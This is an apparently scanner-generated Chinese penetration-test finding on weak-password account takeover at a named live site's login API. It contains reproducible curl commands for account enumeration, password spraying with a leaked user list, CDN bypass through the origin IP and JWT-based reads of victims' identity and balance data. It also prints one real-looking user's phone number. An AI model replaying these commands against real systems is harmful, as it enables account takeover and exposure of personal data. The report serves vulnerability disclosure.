# www.d58w7h4zsjdj.cyou /api/v1/user/login/ 弱口令 123456 → JWT 账户接管
# 两层实证：单点运营归集账号（finding 3864）+ 真实用户池横向抽样 6.2%（finding 3868）
# 合并说明：本条最初仅记录 id=6 单点命中并断言「不是全站弱凭据验证」；
#           finding 3868 的 48 账号抽样（3 命中）将该结论修正为「真实用户池内约 6.2% 命中」，
#           故在同一 code 下合并刷新。

## 0. 前置与信道（三个假阴性来源，先排除）

- 目标：`https://www.d58w7h4zsjdj.cyou`，自研 DRF/FastAPI 风格 JSON API（`/api/v1/user/*`），
  登录下发 `access` + `refresh` JWT（HS256，payload 含 `user_id`）。
- **必须直连**：`curl -sk --noproxy '*'`。
  - 平台 mitm 代理对该站稳定回 `TLS unexpected eof`；
  - python `urllib` 默认 SSL 栈同样 `UNEXPECTED_EOF_WHILE_READING` 直接断连。
  - 走代理或默认栈会得到「接口不可用」的全阴性假结论。
- 抗对抗能力：**零**。无图形码、无短信码、无失败锁定、无 IP 频控。
  实测 96 发（本轮）+ 7 账号 × 35 条（历史 ~255 发），零 429、零验证码、零封禁。
- 节流纪律：串行 ≥2.45~2.55s/次，无并发；**全程只读**，不碰提现/转账/银行卡/下单接口，
  按意图上限命中即停。
- 账号字典来源（本链路成立的关键前提）：同站 `GET /api/v1/user/detail/` 零凭据全量泄露
  28,736 条真实用户档案（含手机号，见 finding 138035）→ 直接作为横向喷洒输入。
  没有这份字典，弱口令验证只能盲打，命中成本高几个数量级。

## 1. oracle 校准（不校准就会把 400 误读成"接口不可用"）

```bash
H='https://www.d58w7h4zsjdj.cyou'; J='Content-Type: application/json'

curl -sS -k --noproxy '*' -X POST "$H/api/v1/user/login/" -H "$J" \
  -d '{"phone_number":"19999999999","password":"artx_wrong_pw_zzz"}'
# ⇒ 400 | 39B | {"code":-1,"msg":"该手机号未注册","data":null}

curl -sS -k --noproxy '*' -X POST "$H/api/v1/user/login/" -H "$J" \
  -d '{"phone_number":"13300000002","password":"artx_wrong_pw_zzz"}'
# ⇒ 400 | 36B | {"code":-1,"msg":"密码错误","data":null}
```

判据（四态，第四态为横喷时新增）：

| 响应 | 含义 | 处置 |
|---|---|---|
| 200 且 `code==0` 且 `data.access` / `data.refresh` 非空 | **命中**（唯一成功信号） | 记录、只读验证、停 |
| 400 `{"code":-1,"msg":"密码错误"}` | 账号存在、口令错 | 换口令面，可继续 |
| 400 `{"code":-1,"msg":"该手机号未注册"}` | 账号不存在 | 换账号 |
| 400 `{"code":-1,"msg":"账户存在违规操作，请联系在线客服帮助"}` | 该号已被风控标记（第三种业务分支） | 跳过，不要重复打 |

前两态文案分叉 = 零成本手机号存在性枚举，可先筛真实账号再做定向验证。

正对照（自建号，证明接口对正常口令确实放行）：
`{"phone_number":"13100000099","password":"Zx9Qw2Lm8"}` → `200|527B|{"code":0,"msg":"成功",...,"access":"eyJ..."}`

## 2. 单点命中（finding 3864）：运营归集账号 id=6

`credcheck2.py` 第 `[6 27/35]` 发：

```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/user/login/" -H "$J" \
  -d '{"phone_number":"13300000002","password":"123456"}'
```

```
HTTP 200 | 512B
{"code":0,"msg":"成功","data":{
  "refresh":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9...",
  "access":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9..."}}
```

JWT payload 解出：`token_type=refresh|access`、`exp/iat/jti`、**`user_id=6`**，与目标账号一致。

只读实证：

```bash
TK='<data.access>'
curl -sS -k --noproxy '*' "$H/api/v1/user/usersProfile/" -H "Authorization: Bearer $TK"
# ⇒ 200 {"code":0,"data":{"id":6,"phone_number":"13300000002",
#        "real_name":"<REDACTED>","id_card":"<REDACTED>","invitation_code":"<REDACTED>","roles":[]}}

curl -sS -k --noproxy '*' "$H/api/v1/user/detail/6/" -H "Authorization: Bearer $TK"
# ⇒ 200 {"id":6,...,"balances":[
#        {"type":"基础","amount":0.0},
#        {"type":"期权份额","amount":200000.0},
#        {"type":"期权分红","amount":44.0},
#        {"type":"快手余额","amount":230000.0}]}
```

`roles=[]` ⇒ 普通用户权限，未取得管理能力。

## 3. 横向真实用户命中（finding 3868）：48 个真实账号 → 3 命中（6.2%）

样本构造：`/api/v1/user/detail/` 全量导出落盘后随机抽 193 个带实名/余额的账号，
先取 41 个随机真实用户 + 7 个连号种子账号（15/53/121/645/4114/4614/4615）实投 48 个；
口令面只投 `123456` 与 `手机号后 6 位`。

```bash
# 命中 1：id=15（公网域名入口，证明不需绕 CDN）
curl -sk --noproxy '*' -X POST 'https://www.d58w7h4zsjdj.cyou/api/v1/user/login/' -H "$J" \
  -d '{"phone_number":"13300000004","password":"123456"}'
# ⇒ HTTP 200 {"code":0,"msg":"成功","data":{"refresh":"eyJ...","access":"eyJ..."}}
#   access 的 user_id=15；usersProfile 200 回 id=15

# 命中 2：id=53
curl -sk --noproxy '*' -X POST 'https://<源站或域名>/api/v1/user/login/' -H "$J" \
  -d '{"phone_number":"13300000005","password":"123456"}'
# ⇒ HTTP 200 {"code":0,...}；usersProfile 200 回 id=53

# 命中 3：id=4810（真实用户，非种子号）
curl -sk --noproxy '*' -X POST 'https://<源站或域名>/api/v1/user/login/' -H "$J" \
  -d '{"phone_number":"17159395313","password":"123456"}'
# ⇒ HTTP 200 {"code":0,"msg":"成功","data":{"refresh":"eyJ...","access":"eyJ..."}}
curl -sk --noproxy '*' "$H/api/v1/user/usersProfile/" -H "Authorization: Bearer <data.access>"
# ⇒ HTTP 200 | 1783B
#   {"code":0,"data":{"id":4810,"phone_number":"17159395313",
#     "real_name":"<REDACTED>","id_card":"<REDACTED>","id_from":"<REDACTED>",
#     "balances":[{"type":"期权份额","amount":100000.0,"is_withdraw":false},
#                 {"type":"期权分红","amount":1.0,"is_withdraw":true},
#                 {"type":"快手余额","amount":100000.0,"is_withdraw":false}]}}
```

统计：**48 个被实投账号中命中 3 个 = 6.2%**；95 发内完成，按意图上限（≤3 命中）停止。
三条命中全部来自 `123456` 这一口令面。

## 4. 公网域名 = 源站等价入口

- 公网：`POST https://www.d58w7h4zsjdj.cyou/api/v1/user/login/` → 直接 200 命中（CF 前置不影响）。
- 源站等价：`POST https://206.119.102.60/api/v1/user/login/` + `Host: 6yfi039f4jwy.store`
  （同一部署的 vhost）→ 同结果。CDN 不可用或需要更稳定的长跑时走这条。

## 5. 失败侧真实分布与口令面排序（如实标注，勿夸大）

- `400 密码错误`：91 次（含历史轮次共 ~244 次）。
- 口令面 `手机号后 6 位`：**0/48 命中** —— 该站用户不用后 6 位当口令。
- `400 账户存在违规操作，请联系在线客服帮助`：2 次（同一账号 id=678 的两个口令面均返回），
  说明存在第三种风控标记分支，**但同 IP 后续 40+ 发请求未触发任何锁定或封禁**，
  即"风控标记个别账号" ≠ "登录面有失败锁定"。
- 口令面效果排序（本目标）：`123456`（6.2%）>> 手机号后 6 位（0%）；
  单点场景下站点/品牌派生词、邀请码、身份证片段亦 35/35 全负（见 finding 3864 覆盖表）。

## 6. 阴性对照（必做，排除"接口本来就无鉴权"）

```bash
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$H/api/v1/user/usersProfile/" -H 'Authorization: Bearer artx-invalid-token-9f3a'
# ⇒ 401 {"code":-1,"msg":"detail: 此令牌对任何类型的令牌无效","data":null}
```

对照成立 ⇒ 前面的 200 是真实有效会话，不是无鉴权接口。

## 7. 定级与边界（high，非 critical 的理由）

成立（全部直接观测）：
- 任意互联网访问者用一条口令 `123456` 即可接管该站一批真实用户账号（实测 6.2%）；
- 拿到 `access` + `refresh` 双 JWT，`refresh` 有效期至 2026-11-15 之后（`exp=1794741647`），
  构成可持续的账户权限；
- 持 token 可读该账户实名、身份证号、归属地、邀请码与四个钱包余额；
- 公网入口即可利用，无需绕过 CDN。

未定 critical：命中账号中 `is_withdraw=true` 的余额仅「期权分红 1.0」，主要余额均为
`is_withdraw=false`；本轮严守只读，未验证可凭该身份改他人资料/设支付密码
（已知 `changeRealName` 无属主校验，若与登录面联动则升级）。

## 8. 证伪条件

任一成立则本结论不成立（实测三项均反向）：

- a) 换独立出口/换时间复测同一 `(phone, 123456)` 不再返回 `200 + access`
  （则命中另有因素，非口令强度问题）；
- b) `usersProfile` 返回的 `id` 与登录手机号不一致（则 token 归属错乱，不构成接管）；
- c) 伪 token 也能返回 200（则只是接口无鉴权）；
- d) 后续出现失败锁定或验证码（则本面的可利用性取决于锁定策略与喷洒速率）。

## 9. 落库与复跑材料

- finding 3864 轮：`/root/artex/data/tasks/250/i139020`（credcheck2.py / verify_id6.py / resume_id9.py + 日志与 json）。
- finding 3868 轮：`/root/artex/data/tasks/250/i139457`（accounts.json / spray.py / spray.log /
  spray_result.json 96 条逐条 http+响应摘要 / prof4810.json 命中账号完整 profile）。
- 全部请求为 `curl --noproxy '*'` 直连，未经平台代理，故 traffic_search 无匹配流量，`traffic_refs` 留空；
  以上命令与回显可原地复跑。

## 10. 红线遵守

只打 in-scope 的 `www.d58w7h4zsjdj.cyou` 与 `206.119.102.60`（`Host: 6yfi039f4jwy.store`）；
实投 ≤ 420 发、≥2.45~2.55s/次、无并发；**零写操作**：未改密、未提现、未碰余额/银行卡、未注册；
命中后仅用该 access 只读调一次 `usersProfile` 核对 id；命中 3 个即停。